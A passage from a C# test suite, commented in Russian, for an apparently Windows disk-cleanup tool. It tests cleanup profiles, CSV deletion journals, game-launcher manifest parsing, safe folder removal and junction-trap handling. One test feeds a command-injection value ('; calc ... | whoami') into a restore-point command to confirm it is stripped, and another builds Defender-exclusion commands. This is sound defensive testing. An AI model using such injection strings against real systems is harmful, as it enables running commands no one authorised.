                addProc.IndexOf("Add-MpPreference -ExclusionProcess $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0 ||
                addExt.IndexOf("Add-MpPreference -ExclusionExtension $env:DT_EXCL_VALUE", StringComparison.Ordinal) < 0)
            {
                throw new Exception("BuildDefenderAddCommand не использует безопасную переменную $env:DT_EXCL_VALUE!");
            }
            if (!string.IsNullOrEmpty(addNone))
            {
                throw new Exception("BuildDefenderAddCommand(None) должен возвращать пустую строку!");
            }
        }

        private static void TestWritableDataDirectory(string sandbox)
        {
            // 1. Доступная для записи папка — должна вернуться она сама, без остаточных .tmp файлов
            string writableDir = Path.Combine(sandbox, "writable_preferred");
            string unusedFallback = Path.Combine(sandbox, "unused_fallback\\DiskTriage");
            Directory.CreateDirectory(writableDir);

            string resolvedWritable = FormatHelper.ResolveWritableDataDirectory(writableDir, unusedFallback);
            if (!string.Equals(resolvedWritable, writableDir, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("ResolveWritableDataDirectory вернул неверный путь для доступной папки: " + (resolvedWritable ?? "null"));
            }

            string[] leftovers = Directory.GetFiles(writableDir, "*.tmp");
            if (leftovers.Length > 0)
            {
                throw new Exception("После проверки записи остались пробные .tmp файлы: " + leftovers[0]);
            }
            if (Directory.Exists(unusedFallback))
            {
                throw new Exception("Запасная папка не должна создаваться, когда основная доступна для записи.");
            }

            // 2. Недоступный путь (существующий файл вместо папки) — должен перейти на fallbackDir и создать её
            string fileBlockingDir = Path.Combine(sandbox, "not_a_directory_marker");
            File.WriteAllText(fileBlockingDir, "readonly-marker");
            string fallbackDir = Path.Combine(sandbox, "fallback_appdata\\DiskTriage");

            string resolvedFallback = FormatHelper.ResolveWritableDataDirectory(fileBlockingDir, fallbackDir);
            if (!string.Equals(resolvedFallback, fallbackDir, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("ResolveWritableDataDirectory не переключился на запасную папку: " + (resolvedFallback ?? "null"));
            }
            if (!Directory.Exists(fallbackDir))
            {
                throw new Exception("Запасная папка не была создана автоматически: " + fallbackDir);
            }

            // 3. Проверка хелперов на базе GetWritableDataDirectory()
            string dataDir = FormatHelper.GetWritableDataDirectory();
            if (string.IsNullOrEmpty(dataDir) || !Directory.Exists(dataDir))
            {
                throw new Exception("GetWritableDataDirectory() вернул недоступную папку: " + (dataDir ?? "null"));
            }

            string rulesDir = FormatHelper.GetWritableRulesDirectory();
            string backupsDir = FormatHelper.GetBackupsDirectory();
            string logsDir = FormatHelper.GetLogsDirectory();
            string trustedPath = FormatHelper.GetTrustedStorePath();
            string settingsPath = FormatHelper.GetSettingsPath();

            if (!rulesDir.StartsWith(dataDir, StringComparison.OrdinalIgnoreCase) ||
                !backupsDir.StartsWith(dataDir, StringComparison.OrdinalIgnoreCase) ||
                !logsDir.StartsWith(dataDir, StringComparison.OrdinalIgnoreCase) ||
                !trustedPath.StartsWith(dataDir, StringComparison.OrdinalIgnoreCase) ||
                !settingsPath.StartsWith(dataDir, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("Один из хелперов путей не использует GetWritableDataDirectory().");
            }
            if (!string.Equals(TrustStore.DefaultPath, trustedPath, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("TrustStore.DefaultPath должен совпадать с FormatHelper.GetTrustedStorePath().");
            }
        }

        private static CleanupItem FindCleanupById(List<CleanupItem> items, string id)
        {
            for (int i = 0; i < items.Count; i++)
            {
                if (string.Equals(items[i].Id, id, StringComparison.OrdinalIgnoreCase))
                {
                    return items[i];
                }
            }
            return null;
        }

        private static void AssertNoUnsafeProfileChecks(List<CleanupItem> items, CleanupProfile profile)
        {
            for (int i = 0; i < items.Count; i++)
            {
                CleanupItem ci = items[i];
                if (ci.Zone != RiskZone.Green || ci.InspectOnly || ci.Source != CleanupSource.BuiltIn)
                {
                    if (ci.IsChecked || ci.DefaultChecked)
                    {
                        throw new Exception("КРИТИЧНО: профиль " + profile.ToString() + " отметил запрещённый пункт: " + ci.Id + " (Zone=" + ci.Zone + ", InspectOnly=" + ci.InspectOnly + ", Source=" + ci.Source + ")");
                    }
                }
            }
        }

        private static void TestCleanupProfilesAndSettings(string sandbox)
        {
            // 1. Сохранение и загрузка AppSettings (settings.ini) в песочнице
            string settingsFile = Path.Combine(sandbox, "settings_test\\settings.ini");

            AppSettings defaultLoaded = AppSettings.Load(settingsFile);
            if (defaultLoaded.CleanupProfile != CleanupProfile.Normal || defaultLoaded.TempMinAgeHours != 24)
            {
                throw new Exception("AppSettings.Load для отсутствующего файла должен возвращать Normal и 24ч!");
            }

            AppSettings toSave = new AppSettings();
            toSave.CleanupProfile = CleanupProfile.MediaDesign;
            toSave.TempMinAgeHours = 48;
            if (!toSave.Save(settingsFile) || !File.Exists(settingsFile))
            {
                throw new Exception("AppSettings.Save не создал файл settings.ini!");
            }

            AppSettings reloaded = AppSettings.Load(settingsFile);
            if (reloaded.CleanupProfile != CleanupProfile.MediaDesign || reloaded.TempMinAgeHours != 48)
            {
                throw new Exception("AppSettings.Load прочитал неверные значения: " + reloaded.CleanupProfile + " / " + reloaded.TempMinAgeHours);
            }

            // 2. Построение каталога + добавление синтетического Winapp2-пункта (даже если бы он был Green и предварительно отмечен!)
            string osRoot = FormatHelper.NormalizeDriveRoot(Path.GetPathRoot(Environment.SystemDirectory));
            List<CleanupItem> items = CleanupCatalog.BuildCatalog(osRoot, false, CleanupProfile.Normal);

            CleanupItem fakeWinapp2 = new CleanupItem();
            fakeWinapp2.Id = "winapp2_fake_rule";
            fakeWinapp2.Name = "Synthetic Winapp2 Rule";
            fakeWinapp2.Source = CleanupSource.Winapp2;
            fakeWinapp2.Zone = RiskZone.Green;
            fakeWinapp2.InspectOnly = false;
            fakeWinapp2.DefaultChecked = true;
            fakeWinapp2.IsChecked = true;
            items.Add(fakeWinapp2);

            // Повторно применяем Normal и проверяем
            CleanupCatalog.ApplyProfile(items, CleanupProfile.Normal);
            AssertNoUnsafeProfileChecks(items, CleanupProfile.Normal);

            CleanupItem cTemp = FindCleanupById(items, "green_temp");
            CleanupItem cBrowsers = FindCleanupById(items, "green_browsers");
            CleanupItem cGpu = FindCleanupById(items, "green_gpu");
            CleanupItem cGames = FindCleanupById(items, "green_games");
            CleanupItem cDev = FindCleanupById(items, "green_dev");
            CleanupItem cAdobe = FindCleanupById(items, "green_adobe");
            CleanupItem cFigma = FindCleanupById(items, "green_figma");
            CleanupItem cUnity = FindCleanupById(items, "green_unity_cache");
            CleanupItem cPsScratch = FindCleanupById(items, "green_ps_scratch");
            CleanupItem cRecycle = FindCleanupById(items, "green_recycle");

            if (cTemp == null || cBrowsers == null || cGpu == null || cGames == null ||
                cDev == null || cAdobe == null || cFigma == null || cUnity == null ||
                cPsScratch == null || cRecycle == null)
            {
                throw new Exception("В каталоге очистки отсутствуют ожидаемые встроенные категории!");
            }

            // Профиль Normal
            if (!cTemp.IsChecked || !cBrowsers.IsChecked || !cGpu.IsChecked)
            {
                throw new Exception("Профиль Normal обязан отмечать green_temp, green_browsers и green_gpu!");
            }
            if (cDev.IsChecked || cAdobe.IsChecked || cFigma.IsChecked || cUnity.IsChecked ||
                cGames.IsChecked || cPsScratch.IsChecked || cRecycle.IsChecked || fakeWinapp2.IsChecked)
            {
                throw new Exception("Профиль Normal не должен отмечать dev/adobe/figma/unity/games/ps_scratch/recycle/winapp2!");
            }

            // Профиль Developer
            CleanupCatalog.ApplyProfile(items, CleanupProfile.Developer);
            AssertNoUnsafeProfileChecks(items, CleanupProfile.Developer);
            if (!cDev.IsChecked || !cTemp.IsChecked)
            {
                throw new Exception("Профиль Developer обязан отмечать green_dev и базовые кэши!");
            }
            if (cAdobe.IsChecked || cFigma.IsChecked || cUnity.IsChecked || cGames.IsChecked || cPsScratch.IsChecked)
            {
                throw new Exception("Профиль Developer не должен отмечать adobe/figma/unity/games/ps_scratch!");
            }

            // Профиль MediaDesign
            CleanupCatalog.ApplyProfile(items, CleanupProfile.MediaDesign);
            AssertNoUnsafeProfileChecks(items, CleanupProfile.MediaDesign);
            if (!cAdobe.IsChecked || !cFigma.IsChecked || !cUnity.IsChecked || !cTemp.IsChecked)
            {
                throw new Exception("Профиль MediaDesign обязан отмечать green_adobe, green_figma, green_unity_cache и базовые кэши!");
            }
            if (cDev.IsChecked || cGames.IsChecked || cPsScratch.IsChecked)
            {
                throw new Exception("Профиль MediaDesign не должен отмечать green_dev, green_games или green_ps_scratch!");
            }

            // Профиль Gaming
            CleanupCatalog.ApplyProfile(items, CleanupProfile.Gaming);
            AssertNoUnsafeProfileChecks(items, CleanupProfile.Gaming);
            if (!cGames.IsChecked || !cGpu.IsChecked || !cTemp.IsChecked)
            {
                throw new Exception("Профиль Gaming обязан отмечать green_games, green_gpu и базовые кэши!");
            }
            if (cDev.IsChecked || cAdobe.IsChecked || cFigma.IsChecked || cUnity.IsChecked || cPsScratch.IsChecked)
            {
                throw new Exception("Профиль Gaming не должен отмечать dev/adobe/figma/unity/ps_scratch!");
            }
        }

        private static void TestCleanJournalAndRestorePoint(string sandbox)
        {
            string testDir = Path.Combine(sandbox, "journal_test_dir");
            Directory.CreateDirectory(testDir);

            string commaFile = Path.Combine(testDir, "cache, item 1.tmp");
            string normalFile = Path.Combine(testDir, "normal.tmp");
            File.WriteAllBytes(commaFile, new byte[1234]);
            File.WriteAllBytes(normalFile, new byte[567]);

            CleanupItem item = new CleanupItem();
            item.Id = "test_journal_cat";
            item.Name = "Тестовая категория, кэш";
            item.Zone = RiskZone.Green;
            item.ActionType = CleanupActionType.DeleteDirectoryContents;
            item.MinAgeHours = 0;
            CleanupTarget target = new CleanupTarget();
            target.Path = testDir;
            target.SearchPattern = "*";
            target.Recursive = true;
            item.Targets.Add(target);
            item.AllowedRoots.Add(testDir);

            // 1. DryRun НЕ должен создавать CSV-журнал
            string dryJournalPath = Path.Combine(sandbox, "dry_should_not_exist.csv");
            CleanSummary drySummary = SafeDeleter.Execute(
                "C:\\",
                new List<CleanupItem> { item },
                true,
                CancellationToken.None,
                null,
                null,
                dryJournalPath);

            if (File.Exists(dryJournalPath))
            {
                throw new Exception("DryRun не должен создавать файл CSV-журнала!");
            }
            if (!string.IsNullOrEmpty(drySummary.JournalPath) || drySummary.JournalEntryCount != 0)
            {
                throw new Exception("DryRun не должен заполнять JournalPath / JournalEntryCount!");
            }
            if (!File.Exists(commaFile) || !File.Exists(normalFile))
            {
                throw new Exception("DryRun не должен удалять файлы!");
            }

            // 2. Реальная очистка создаёт потоковый CSV с UTF-8 BOM и корректным RFC-4180 экранированием
            string realJournalPath = Path.Combine(sandbox, "clean-test-journal.csv");
            CleanSummary realSummary = SafeDeleter.Execute(
                "C:\\",
                new List<CleanupItem> { item },
                false,
                CancellationToken.None,
                null,
                null,
                realJournalPath);

            if (!File.Exists(realJournalPath))
            {
                throw new Exception("Реальная очистка не создала CSV-журнал!");
            }
            if (!string.Equals(realSummary.JournalPath, realJournalPath, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("CleanSummary.JournalPath не совпадает с путём журнала!");
            }
            if (realSummary.JournalEntryCount < 2)
            {
                throw new Exception("Ожидалось >= 2 записей в CSV-журнале, получено: " + realSummary.JournalEntryCount);
            }

            byte[] rawBytes = File.ReadAllBytes(realJournalPath);
            if (rawBytes.Length < 3 || rawBytes[0] != 0xEF || rawBytes[1] != 0xBB || rawBytes[2] != 0xBF)
            {
                throw new Exception("CSV-журнал обязан иметь UTF-8 BOM (0xEF 0xBB 0xBF) для Excel!");
            }

            string csvText = Encoding.UTF8.GetString(rawBytes, 3, rawBytes.Length - 3);
            string[] lines = csvText.Split(new string[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries);
            if (lines.Length < 3)
            {
                throw new Exception("В CSV-журнале ожидались заголовок и минимум 2 строки данных, получено строк: " + lines.Length);
            }
            if (lines[0] != "Время,Категория,Путь,Размер (байт),Результат")
            {
                throw new Exception("Неверный заголовок CSV-журнала: " + lines[0]);
            }
            if (csvText.IndexOf("\"" + commaFile + "\"", StringComparison.OrdinalIgnoreCase) < 0)
            {
                throw new Exception("Путь с запятой не был экранирован в двойные кавычки по RFC-4180!");
            }
            if (csvText.IndexOf("\"Тестовая категория, кэш\"", StringComparison.Ordinal) < 0)
            {
                throw new Exception("Название категории с запятой не было экранировано в двойные кавычки!");
            }

            // 3. HtmlReportGenerator выводит блок журнала и количество записей
            string html = HtmlReportGenerator.BuildHtml(null, realSummary, null);
            if (html.IndexOf("Журнал удалённых файлов", StringComparison.Ordinal) < 0)
            {
                throw new Exception("HTML-отчёт не содержит блок «Журнал удалённых файлов»!");
            }
            if (html.IndexOf("clean-test-journal.csv", StringComparison.OrdinalIgnoreCase) < 0 ||
                html.IndexOf(realSummary.JournalEntryCount.ToString() + "</span> записей", StringComparison.Ordinal) < 0)
            {
                throw new Exception("HTML-отчёт не содержит имя CSV-журнала или число записей!");
            }

            // 4. Санитаризация команды Checkpoint-Computer (БЕЗ реального запуска Checkpoint-Computer!)
            string cmd = SystemInspectors.BuildRestorePointCommand("DiskTriage; calc 'test' \"x\" | whoami");
            if (cmd.IndexOf("Checkpoint-Computer", StringComparison.Ordinal) < 0 ||
                cmd.IndexOf("MODIFY_SETTINGS", StringComparison.Ordinal) < 0)
            {
                throw new Exception("BuildRestorePointCommand не содержит Checkpoint-Computer / MODIFY_SETTINGS: " + cmd);
            }
            if (cmd.IndexOf(';') >= 0 || cmd.IndexOf('|') >= 0)
            {
                throw new Exception("BuildRestorePointCommand не удалил опасные символы ';' или '|': " + cmd);
            }
            string emptyCmd = SystemInspectors.BuildRestorePointCommand(";;;''\"\"");
            if (emptyCmd.IndexOf("-Description 'DiskTriage'", StringComparison.Ordinal) < 0)
            {
                throw new Exception("BuildRestorePointCommand при пустом описании должен подставлять 'DiskTriage': " + emptyCmd);
            }
        }

        private static void TestAppGameDetectorAndLaunchers(string sandbox)
        {
            // 1. Парсинг Steam libraryfolders.vdf (несколько библиотек + экранированные \\)
            string vdf =
                "\"libraryfolders\"\r\n" +
                "{\r\n" +
                "  \"0\" { \"path\" \"C:\\\\Program Files (x86)\\\\Steam\" }\r\n" +
                "  \"1\" { \"path\" \"D:\\\\SteamLibrary\" }\r\n" +
                "  \"2\" { \"path\" \"E:\\\\Games\\\\Steam\" }\r\n" +
                "}\r\n";
            List<string> libs = AppGameDetector.ParseSteamLibraryFoldersVdf(vdf);
            if (libs.Count != 3 ||
                !string.Equals(libs[0], @"C:\Program Files (x86)\Steam", StringComparison.OrdinalIgnoreCase) ||
                !string.Equals(libs[1], @"D:\SteamLibrary", StringComparison.OrdinalIgnoreCase) ||
                !string.Equals(libs[2], @"E:\Games\Steam", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("ParseSteamLibraryFoldersVdf неверно разобрал библиотеки: count=" + libs.Count);
            }

            // 2. Парсинг Steam appmanifest_*.acf
            string acf =
                "\"AppState\"\r\n" +
                "{\r\n" +
                "  \"appid\" \"1091500\"\r\n" +
                "  \"name\" \"Cyberpunk 2077\"\r\n" +
                "  \"installdir\" \"Cyberpunk 2077\"\r\n" +
                "  \"SizeOnDisk\" \"75161927680\"\r\n" +
                "}\r\n";
            string appId;
            string name;
            string installDir;
            long sizeOnDisk;
            if (!AppGameDetector.ParseSteamAppManifestAcf(acf, out appId, out name, out installDir, out sizeOnDisk) ||
                appId != "1091500" || name != "Cyberpunk 2077" || installDir != "Cyberpunk 2077" || sizeOnDisk != 75161927680L)
            {
                throw new Exception("ParseSteamAppManifestAcf вернул неверные данные.");
            }

            // 3. Парсинг Epic Manifest JSON (.item)
            string epicJson =
                "{\r\n" +
                "  \"DisplayName\": \"Alan Wake 2\",\r\n" +
                "  \"InstallLocation\": \"D:\\\\EpicGames\\\\AlanWake2\",\r\n" +
                "  \"LaunchExecutable\": \"AlanWake2.exe\",\r\n" +
                "  \"InstallSize\": 89123456789\r\n" +
                "}\r\n";
            string epicName;
            string epicLoc;
            long epicSize;
            string epicExe;
            if (!AppGameDetector.ParseEpicManifestJson(epicJson, out epicName, out epicLoc, out epicSize, out epicExe) ||
                epicName != "Alan Wake 2" || epicLoc != @"D:\EpicGames\AlanWake2" || epicSize != 89123456789L || epicExe != "AlanWake2.exe")
            {
                throw new Exception("ParseEpicManifestJson вернул неверные данные: " + epicName + " / " + epicLoc);
            }

            // 4. Классификация папок в песочнице
            string appsRoot = Path.Combine(sandbox, "AppsTest");
            string unityDir = Path.Combine(appsRoot, "UnityTestGame");
            Directory.CreateDirectory(Path.Combine(unityDir, "Game_Data"));
            File.WriteAllText(Path.Combine(unityDir, "UnityPlayer.dll"), "dll");
            File.WriteAllText(Path.Combine(unityDir, "Game.exe"), "exe");
            File.WriteAllText(Path.Combine(unityDir, "unins000.exe"), "unins");

            AppKind kind;
            string mainExe;
            string localUninst;
            string reason;
            if (!AppGameDetector.ClassifyDirectory(unityDir, false, false, out kind, out mainExe, out localUninst, out reason) ||
                kind != AppKind.Game || string.IsNullOrEmpty(localUninst) ||
                !localUninst.EndsWith("unins000.exe", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("Unity-игра не распозналась корректно: kind=" + kind + ", uninst=" + localUninst);
            }

            string unrealDir = Path.Combine(appsRoot, "UnrealTestGame");
            Directory.CreateDirectory(Path.Combine(unrealDir, @"Engine\Binaries"));
            File.WriteAllText(Path.Combine(unrealDir, "UnrealGame.exe"), "exe");
            if (!AppGameDetector.ClassifyDirectory(unrealDir, false, false, out kind, out mainExe, out localUninst, out reason) ||
                kind != AppKind.Game || reason != "UnrealEngine")
            {
                throw new Exception("Unreal-игра не распозналась корректно: kind=" + kind + ", reason=" + reason);
            }

            string repackDir = Path.Combine(appsRoot, "RepackGame");
            Directory.CreateDirectory(repackDir);
            File.WriteAllText(Path.Combine(repackDir, "unins000.exe"), "unins");
            File.WriteAllText(Path.Combine(repackDir, "PlayGame.exe"), "exe");
            if (!AppGameDetector.ClassifyDirectory(repackDir, true, false, out kind, out mainExe, out localUninst, out reason) ||
                kind != AppKind.Game || string.IsNullOrEmpty(localUninst))
            {
                throw new Exception("Репак внутри Games\\ не распознался как Game с LocalUninstallerPath.");
            }

            string portableDir = Path.Combine(appsRoot, "PortableTool");
            Directory.CreateDirectory(portableDir);
            File.WriteAllText(Path.Combine(portableDir, "tool.exe"), "exe");
            File.WriteAllText(Path.Combine(portableDir, "lib.dll"), "dll");
            if (!AppGameDetector.ClassifyDirectory(portableDir, false, false, out kind, out mainExe, out localUninst, out reason) ||
                kind != AppKind.Portable)
            {
                throw new Exception("Портативная программа не распозналась как Portable: kind=" + kind);
            }

            string moviesDir = Path.Combine(appsRoot, "MoviesOnly");
            Directory.CreateDirectory(moviesDir);
            File.WriteAllText(Path.Combine(moviesDir, "movie.mkv"), "mkv");
            if (AppGameDetector.ClassifyDirectory(moviesDir, true, false, out kind, out mainExe, out localUninst, out reason))
            {
                throw new Exception("Папка с фильмами без .exe НЕ должна распознаваться как приложение!");
            }

            string installerOnlyDir = Path.Combine(appsRoot, "InstallerOnly");
            Directory.CreateDirectory(installerOnlyDir);
            File.WriteAllText(Path.Combine(installerOnlyDir, "setup.exe"), "setup");
            if (AppGameDetector.ClassifyDirectory(installerOnlyDir, true, false, out kind, out mainExe, out localUninst, out reason))
            {
                throw new Exception("Одиночный setup.exe НЕ должен распознаваться как установленная игра/программа!");
            }

            // 5. Дедупликация по каноническому пути
            DetectedAppEntry eReg = new DetectedAppEntry();
            eReg.Name = "UnityTestGame";
            eReg.Kind = AppKind.Program;
            eReg.Source = AppDetectionSource.Registry;
            eReg.LauncherName = "Реестр";
            eReg.InstallPath = unityDir + "\\";
            eReg.Version = "1.2.3";
            eReg.Publisher = "Test Studio";

            DetectedAppEntry eSteam = new DetectedAppEntry();
            eSteam.Name = "UnityTestGame Steam";
            eSteam.Kind = AppKind.Game;
            eSteam.Source = AppDetectionSource.Launcher;
            eSteam.LauncherName = "Steam";
            eSteam.InstallPath = unityDir.ToLowerInvariant();
            eSteam.LocalUninstallerPath = Path.Combine(unityDir, "unins000.exe");
            eSteam.SizeBytes = 1024L * 1024L * 500L;

            List<DetectedAppEntry> deduped = AppGameDetector.DeduplicateAndMerge(new List<DetectedAppEntry> { eReg, eSteam });
            if (deduped.Count != 1)
            {
                throw new Exception("DeduplicateAndMerge должен объединить 2 записи с одинаковым путём, получено: " + deduped.Count);
            }
            if (deduped[0].Kind != AppKind.Game || deduped[0].LauncherName != "Steam" ||
                deduped[0].Version != "1.2.3" || string.IsNullOrEmpty(deduped[0].LocalUninstallerPath))
            {
                throw new Exception("DeduplicateAndMerge неверно слил метаданные (Kind/Launcher/Version/LocalUninstaller).");
            }
        }

        private static void TestAppGameSafetyAndRemoval(string sandbox)
        {
            // 1. Все критичные системные, пользовательские, облачные и контейнерные пути ДОЛЖНЫ блокироваться
            string[] mustBlock = new string[]
            {
                @"C:\",
                @"C:\Windows",
                @"C:\Program Files",
                @"C:\Program Files\MyApp",
                @"C:\Program Files (x86)\MyApp",
                @"C:\ProgramData\MyApp",
                @"C:\Users",
                @"C:\Users\study",
                @"C:\Users\study\Desktop\MyApp",
                @"C:\Users\study\Documents\MyApp",
                @"C:\Users\study\Downloads\MyApp",
                @"C:\Users\study\AppData\Local\Programs\MyApp",
                @"D:\Games",
                @"D:\Игры",
                @"D:\Portable",
                @"D:\Soft",
                @"D:\SteamLibrary\steamapps\common",
                @"\\server\share\game",
                @"D:\Games\..\Windows"
            };

            for (int i = 0; i < mustBlock.Length; i++)
            {
                string reason;
                if (AppGameDetector.CanSafeRemoveFolder(mustBlock[i], out reason))
                {
                    throw new Exception("КРИТИЧНО: CanSafeRemoveFolder НЕ заблокировал опасный путь: " + mustBlock[i]);
                }
            }

            // 2. Тестовая папка игры в песочнице (включая .ttf и .pdf внутри игры + junction-ловушку)
            string gamesContainer = Path.Combine(sandbox, "Games");
            string gameDir = Path.Combine(gamesContainer, "TestUnityGame");
            Directory.CreateDirectory(gameDir);
            File.WriteAllText(Path.Combine(gameDir, "UnityPlayer.dll"), "unity");
            File.WriteAllText(Path.Combine(gameDir, "Game.exe"), "game-binary-payload");
            File.WriteAllText(Path.Combine(gameDir, "ui_font.ttf"), "embedded-game-font");
            File.WriteAllText(Path.Combine(gameDir, "manual.pdf"), "game-manual");

            string outsideTarget = Path.Combine(sandbox, "OutsideKeepAlive");
            Directory.CreateDirectory(outsideTarget);
            string outsideFile = Path.Combine(outsideTarget, "do_not_touch.txt");
            File.WriteAllText(outsideFile, "MUST_SURVIVE");

            string innerJunction = Path.Combine(gameDir, "evil_link");
            string cmdOut;
            SystemInspectors.RunProcessCapture("cmd.exe", "/c mklink /J \"" + innerJunction + "\" \"" + outsideTarget + "\"", 5000, out cmdOut);

            try
            {
                string blockReason;
                // Контейнер Games внутри песочницы тоже должен блокироваться
                if (AppGameDetector.CanSafeRemoveFolderInternal(gamesContainer, true, out blockReason))
                {
                    throw new Exception("CanSafeRemoveFolderInternal должен блокировать контейнерную папку Games!");
                }
                // Сама junction-ссылка должна блокироваться
                if (NativeWin32.ExistsSafe(innerJunction) && AppGameDetector.CanSafeRemoveFolderInternal(innerJunction, true, out blockReason))
                {
                    throw new Exception("CanSafeRemoveFolderInternal должен блокировать junction-ссылку!");
                }
                // Конкретная дочерняя папка игры в песочнице должна быть разрешена при allowTempSandbox=true
                if (!AppGameDetector.CanSafeRemoveFolderInternal(gameDir, true, out blockReason))
                {
                    throw new Exception("CanSafeRemoveFolderInternal отклонил валидную дочернюю папку игры: " + blockReason);
                }

                // 3. Безопасное удаление (sendToRecycleBin = false) с CSV-журналом
                DetectedAppEntry entry = new DetectedAppEntry();
                entry.Name = "TestUnityGame";
                entry.Kind = AppKind.Game;
                entry.InstallPath = gameDir;

                string journalCsv = Path.Combine(sandbox, "app-remove-journal.csv");
                AppRemoveResult remRes;
                using (CleanJournalWriter jw = new CleanJournalWriter(journalCsv))
                {
                    remRes = AppGameDetector.SafeRemoveAppFolder(entry, false, false, true, CancellationToken.None, jw);
                }

                // Все обычные файлы игры (включая .ttf и .pdf!) должны быть удалены
                if (File.Exists(Path.Combine(gameDir, "Game.exe")) ||
                    File.Exists(Path.Combine(gameDir, "ui_font.ttf")) ||
                    File.Exists(Path.Combine(gameDir, "manual.pdf")))
                {
                    throw new Exception("SafeRemoveAppFolder не удалил внутренние файлы игры (.exe/.ttf/.pdf)!");
                }
                if (remRes.DeletedFiles < 4)
                {
                    throw new Exception("Ожидалось удаление >= 4 файлов игры, удалено: " + remRes.DeletedFiles);
                }
                // Внешняя цель junction ОБЯЗАНА выжить!
                if (!File.Exists(outsideFile))
                {
                    throw new Exception("КРИТИЧНО: SafeRemoveAppFolder зашёл внутрь junction и удалил внешний файл!");
                }
                // Запись в CSV-журнале обязана присутствовать
                if (!File.Exists(journalCsv))
                {
                    throw new Exception("CSV-журнал удаления игры не был создан!");
                }
                string csv = File.ReadAllText(journalCsv, Encoding.UTF8);
                if (csv.IndexOf("Игры и программы", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("TestUnityGame", StringComparison.OrdinalIgnoreCase) < 0)
                {
                    throw new Exception("CSV-журнал не содержит запись об удалении TestUnityGame!");
                }
            }
            finally
            {
                if (NativeWin32.ExistsSafe(innerJunction))
                {
                    try { SystemInspectors.RunProcessCapture("cmd.exe", "/c rmdir \"" + innerJunction + "\"", 5000, out cmdOut); } catch { }
                }
            }
        }

        private static void TestAutoCacheHunter(string sandbox)
        {
            string root = Path.Combine(sandbox, "autocache_test");
            string local = Path.Combine(root, "Local");
            Directory.CreateDirectory(local);

            // 1. UnknownElectronApp: 3 безопасных кэша + 3 защищённых папки с данными
            string appDir = Path.Combine(local, "UnknownElectronApp");
            string gpuCache = Path.Combine(appDir, "GPUCache");
            string codeCache = Path.Combine(appDir, "Code Cache");
            string cacheData = Path.Combine(appDir, "Cache\\Cache_Data");
            string localStorage = Path.Combine(appDir, "Local Storage\\leveldb");
            string indexedDb = Path.Combine(appDir, "IndexedDB");
            string cookies = Path.Combine(appDir, "Cookies");

            Directory.CreateDirectory(gpuCache);
            Directory.CreateDirectory(codeCache);
            Directory.CreateDirectory(cacheData);
            Directory.CreateDirectory(localStorage);
            Directory.CreateDirectory(indexedDb);
            Directory.CreateDirectory(cookies);

            File.WriteAllText(Path.Combine(gpuCache, "shader.bin"), "gpu");
            File.WriteAllText(Path.Combine(codeCache, "js.bin"), "code");
            File.WriteAllText(Path.Combine(cacheData, "data_0"), "cache");
            File.WriteAllText(Path.Combine(localStorage, "0001.ldb"), "secret");
            File.WriteAllText(Path.Combine(indexedDb, "db.dat"), "secret");
            File.WriteAllText(Path.Combine(cookies, "cookies.db"), "secret");

            // 2. Неподтверждённый Cache (нет Chromium-соседей и внутренних маркеров)
            string unconfirmedCache = Path.Combine(local, "RandomCustomTool\\Cache");
            Directory.CreateDirectory(unconfirmedCache);
            File.WriteAllText(Path.Combine(unconfirmedCache, "custom.dat"), "data");

            // 3. Уже покрытый существующей категорией путь
            string coveredApp = Path.Combine(local, "AlreadyCoveredApp");
            string coveredGpu = Path.Combine(coveredApp, "GPUCache");
            Directory.CreateDirectory(coveredGpu);
            File.WriteAllText(Path.Combine(coveredGpu, "shader.bin"), "covered");

            List<CleanupTarget> found = AutoCacheHunter.DiscoverInRoots(
                new List<string> { local },
                new List<string> { coveredGpu });

            if (found.Count != 3)
            {
                throw new Exception("AutoCacheHunter должен найти ровно 3 безопасных кэша, найдено: " + found.Count);
            }

            HashSet<string> foundPaths = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            for (int i = 0; i < found.Count; i++)
            {
                foundPaths.Add(found[i].Path.TrimEnd('\\'));
            }

            if (!foundPaths.Contains(gpuCache) || !foundPaths.Contains(codeCache) || !foundPaths.Contains(cacheData))
            {
                throw new Exception("AutoCacheHunter не нашёл один из 3 ожидаемых кэшей (GPUCache / Code Cache / Cache\\Cache_Data).");
            }
            if (foundPaths.Contains(localStorage) || foundPaths.Contains(indexedDb) || foundPaths.Contains(cookies) ||
                foundPaths.Contains(unconfirmedCache) || foundPaths.Contains(coveredGpu))
            {
                throw new Exception("AutoCacheHunter захватил запрещённый, неподтверждённый или уже покрытый путь!");
            }
        }

        private static void TestLeftoverHunter(string sandbox)
        {
            if (!LeftoverHunter.IsWhitelistedFolderName("Microsoft") || !LeftoverHunter.IsWhitelistedFolderName("NVIDIA"))
            {
                throw new Exception("Microsoft и NVIDIA обязаны быть в белом списке LeftoverHunter.");
            }
            if (LeftoverHunter.IsWhitelistedFolderName("OrphanedTestApp_XYZ"))
            {
                throw new Exception("Обычное имя папки не должно попадать в белый список LeftoverHunter.");
            }

            string root = Path.Combine(sandbox, "leftover_test\\Local");
            Directory.CreateDirectory(root);

            byte[] payload = new byte[4096];
            DateTime old120 = DateTime.UtcNow.AddDays(-120);
            DateTime old60 = DateTime.UtcNow.AddDays(-60);
            DateTime fresh5 = DateTime.UtcNow.AddDays(-5);

            // Белый список
            string msDir = Path.Combine(root, "Microsoft");
            Directory.CreateDirectory(msDir);
            string msFile = Path.Combine(msDir, "a.bin");
            File.WriteAllBytes(msFile, payload);
            File.SetLastWriteTimeUtc(msFile, old120);

            string nvDir = Path.Combine(root, "NVIDIA");
            Directory.CreateDirectory(nvDir);
            string nvFile = Path.Combine(nvDir, "b.bin");
            File.WriteAllBytes(nvFile, payload);
            File.SetLastWriteTimeUtc(nvFile, old120);

            // Живая программа (в индексе aliveTokens)
            string aliveDir = Path.Combine(root, "ActiveStudioPro");
            Directory.CreateDirectory(aliveDir);
            string aliveFile = Path.Combine(aliveDir, "c.bin");
            File.WriteAllBytes(aliveFile, payload);
            File.SetLastWriteTimeUtc(aliveFile, old120);

